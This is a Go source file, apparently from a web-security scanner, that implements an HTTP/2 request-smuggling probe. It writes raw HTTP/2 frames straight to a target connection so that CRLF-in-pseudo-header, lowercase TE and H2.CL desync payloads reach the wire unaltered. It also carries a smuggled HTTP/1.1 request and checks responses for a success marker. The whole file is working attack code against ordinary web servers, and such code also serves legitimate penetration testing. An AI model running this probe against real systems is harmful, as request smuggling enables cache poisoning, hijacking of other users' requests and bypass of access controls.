package probe

import (
	"context"
	"fmt"
	"net"
	"strings"
	"time"

	"golang.org/x/net/http2"
	"golang.org/x/net/http2/hpack"

	"github.com/skyrimdlyalohov-droid/omnislash/obfuscation"
)

// H2BinarySmuggleProbe writes the socket-free binary generator's exact frames to
// an already dialed HTTP/2 connection. No HTTP library gets to normalise the
// HEADERS block, so CRLF-in-pseudo-header and lowercase TE bytes reach the
// wire unchanged.
type H2BinarySmuggleProbe struct {
	// Modes selects generator families; empty runs all three.
	Modes []string
	// Authority defaults to the target host. Path defaults to the target path.
	Authority string
	Path      string
	Scheme    string
	// DeclaredLength is the H2.CL value. Zero is the classic desync form.
	DeclaredLength int
	// SmuggledBody is the verbatim HTTP/1.1 request carried in surplus DATA.
	SmuggledBody string
	// PseudoTarget is "path" (default) or "authority" for pseudo-CRLF mode.
	PseudoTarget string
	Tag          string
	// OOB injects OMNI_OOB_HOST collision headers into the smuggled HTTP/1.1
	// request. No connection to the collision domain is made.
	OOB bool
	// SuccessContains upgrades the probe from evidence-only to a confirmed finding.
	SuccessContains string

	Attempts   int
	Timeout    time.Duration
	Idle       time.Duration
	MaxBody    int64
	AllowPlain bool // test-only override for net.Pipe conns
}

func (p *H2BinarySmuggleProbe) Name() string { return "h2-binary-smuggle" }

func (p *H2BinarySmuggleProbe) Execute(ctx context.Context, target Target, conn net.Conn) (*Result, error) {
	return nil, fmt.Errorf("%w: use ExecuteMulti", ErrMultiConn)
}

func (p *H2BinarySmuggleProbe) modes() []obfuscation.H2SmuggleMode {
	all := obfuscation.H2SmuggleModes()
	if len(p.Modes) == 0 {
		return all
	}
	out := make([]obfuscation.H2SmuggleMode, 0, len(p.Modes))
	for _, raw := range p.Modes {
		for _, mode := range all {
			if string(mode) == strings.ToLower(strings.TrimSpace(raw)) {
				out = append(out, mode)
				break
			}
		}
	}
	return out
}

func (p *H2BinarySmuggleProbe) ExecuteMulti(ctx context.Context, target Target, source ConnSource) (*Result, error) {
	if source == nil || target.Addr == "" {
		return nil, fmt.Errorf("probe: h2-binary-smuggle needs a target and conn source")
	}
	attempts := p.Attempts
	if attempts <= 0 {
		attempts = 1
	}
	idle := orDuration(p.Idle, time.Second)
	maxBody := orInt64(p.MaxBody, defaultMaxBody)
	authority := p.Authority
	if authority == "" {
		authority = target.HostHeader()
	}
	path := p.Path
	if path == "" {
		path = target.RequestPath()
	}
	scheme := p.Scheme
	if scheme == "" {
		scheme = "https"
	}

	var e *exec
	defer func() {
		if e != nil && e.conn != nil {
			_ = e.conn.Close()
		}
	}()
	first := true

	for _, mode := range p.modes() {
		for attempt := 1; attempt <= attempts; attempt++ {
			if err := ctx.Err(); err != nil {
				if e == nil {
					return nil, err
				}
				return e.finish(), err
			}
			conn, err := source.Dial(ctx)
			if err != nil {
				if e == nil {
					return nil, fmt.Errorf("probe: dial for %s: %w", mode, err)
				}
				return e.finish(), fmt.Errorf("probe: dial for %s (attempt %d): %w", mode, attempt, err)
			}
			if !p.AllowPlain {
				if err := requireALPNh2(conn); err != nil {
					_ = conn.Close()
					if e == nil {
						return nil, err
					}
					return e.finish(), err
				}
			}
			if first {
				e = newExec(ctx, p.Name(), target, conn, p.Timeout, defaultMaxHeader, maxBody)
				first = false
			} else {
				e.attach(conn)
			}

			smuggled := []byte(p.SmuggledBody)
			if p.OOB {
				domain := OOBDomain(path+"/"+string(mode), p.Tag, "")
				if domain != "" {
					smuggled = AppendOOBToSmuggled(smuggled, domain)
				}
			}
			stream, err := obfuscation.BuildH2BinarySmuggle(mode, obfuscation.H2BinaryOptions{
				Method:         "POST",
				Path:           path,
				Authority:      authority,
				Scheme:         scheme,
				DeclaredLength: p.DeclaredLength,
				Smuggled:       smuggled,
				PseudoTarget:   p.PseudoTarget,
				Tag:            p.Tag,
			})
			if err != nil {
				return e.finish(), fmt.Errorf("probe: build %s: %w", mode, err)
			}
			if err := e.write(stream); err != nil {
				return e.finish(), fmt.Errorf("probe: write %s: %w", mode, err)
			}
			e.res.RawPair = &RawPair{Clean: "", Mutated: string(stream), Minimal: string(stream), Mutation: string(mode)}

			fr := http2.NewFramer(conn, conn)
			fr.ReadMetaHeaders = hpack.NewDecoder(4096, nil)
			tunnel := &h2Tunnel{e: e, fr: fr, nextID: 3, maxBody: maxBody, host: authority}
			resp, readErr := tunnel.readStream(ctx, 1, idle)
			if readErr != nil && !isTimeout(readErr) {
				e.addFinding(Finding{Kind: "h2_binary_stream_error", Confidence: ConfidenceLow,
					Detail: fmt.Sprintf("%s attempt %d: %v", mode, attempt, readErr)})
			}
			if resp != nil {
				e.res.Responses = append(e.res.Responses, resp.response(len(e.res.Responses)+1))
				if p.SuccessContains != "" && containsMarker(resp.body, p.SuccessContains) {
					e.addFinding(Finding{Kind: "h2_binary_smuggle_confirmed", Confidence: ConfidenceHigh,
						Detail:   fmt.Sprintf("%s delivered marker %q to stream 1 on attempt %d", mode, p.SuccessContains, attempt),
						Response: len(e.res.Responses)})
					_ = conn.Close()
					e.conn = nil
					return e.finish(), nil
				}
			}
			_ = conn.Close()
			e.conn = nil
		}
	}
	e.addFinding(Finding{Kind: "h2_binary_smuggle_sent", Confidence: ConfidenceLow,
		Detail: fmt.Sprintf("raw frames sent for %d modes; no success marker observed", len(p.modes()))})
	return e.finish(), nil
}

var _ Probe = (*H2BinarySmuggleProbe)(nil)
var _ MultiConnProbe = (*H2BinarySmuggleProbe)(nil)
